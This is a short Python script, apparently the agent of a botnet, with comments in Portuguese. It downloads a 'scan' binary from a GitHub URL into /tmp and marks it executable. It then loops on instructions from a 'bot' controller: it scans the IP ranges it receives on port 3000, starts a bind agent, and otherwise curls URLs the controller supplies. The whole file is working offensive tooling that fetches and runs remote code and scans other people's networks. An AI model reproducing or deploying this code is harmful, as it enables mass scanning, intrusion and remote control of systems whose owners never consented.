import requests
import os , subprocess , time, threading

from recv import  agent_bind
from bot import bot


url_scan='https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'
print('abaixando scann ..... ')
try:

 scan_byte = requests.get(url_scan, timeout=10, verify=False)
 sb = open('/tmp/scan', 'wb')
 sb.write(scan_byte.content)
 sb.close()  #close fd
 os.chmod('/tmp/scan', 777)
 print('pegando a url onde eu vo abaixa os range de ips para o scan consumir')
 
 while (1):
  url_cidr =  bot()  #url and range exclusivo do bot que ta pegando na hora
  if '/'   in url_cidr:

    print('recv by ip/cidr not url')
    r = open('/tmp/range.txt', 'w')
    r.write(url_cidr + '\n')
    r.close()
    os.system("cd /tmp ; ./scan -port 3000  &")
    t1 = threading.Thread(target=agent_bind)
    t1.start()

 
    continue
    

  r = os.system(f"curl -L -k {url_cidr}")
  
 
  time.sleep(5)  #sleep to next round

except Exception as e:

    print(e)
  
 


